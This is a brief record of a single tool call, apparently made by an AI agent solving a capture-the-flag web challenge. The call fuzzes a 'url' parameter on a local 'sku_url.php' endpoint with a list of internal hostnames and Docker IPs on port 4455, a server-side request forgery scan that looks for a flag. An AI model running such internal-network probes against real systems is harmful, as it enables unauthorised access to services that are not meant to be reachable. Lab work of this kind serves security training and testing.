# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"form":{"url":"http://{{params(h)}}:4455/"},"fuzztag":true,"max-body-size":700,"max-requests":30,"method":"POST","regexp-match":"Connection refused|Invalid port|SKU Model Service|flag\\{|404 Not Found|failed to open stream","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php","variables":{"h":["skumodel","web","db","mysql","redis","app","api","backend","php","nginx","flag","admin","model","sku","service","internal","files","storage","upload","sku-model","sku_model","localhost","172.18.0.1","172.18.0.2","172.18.0.3","172.17.0.1","172.17.0.2"]}},"identifier":"enumerate_4455_hosts_round1"}
```

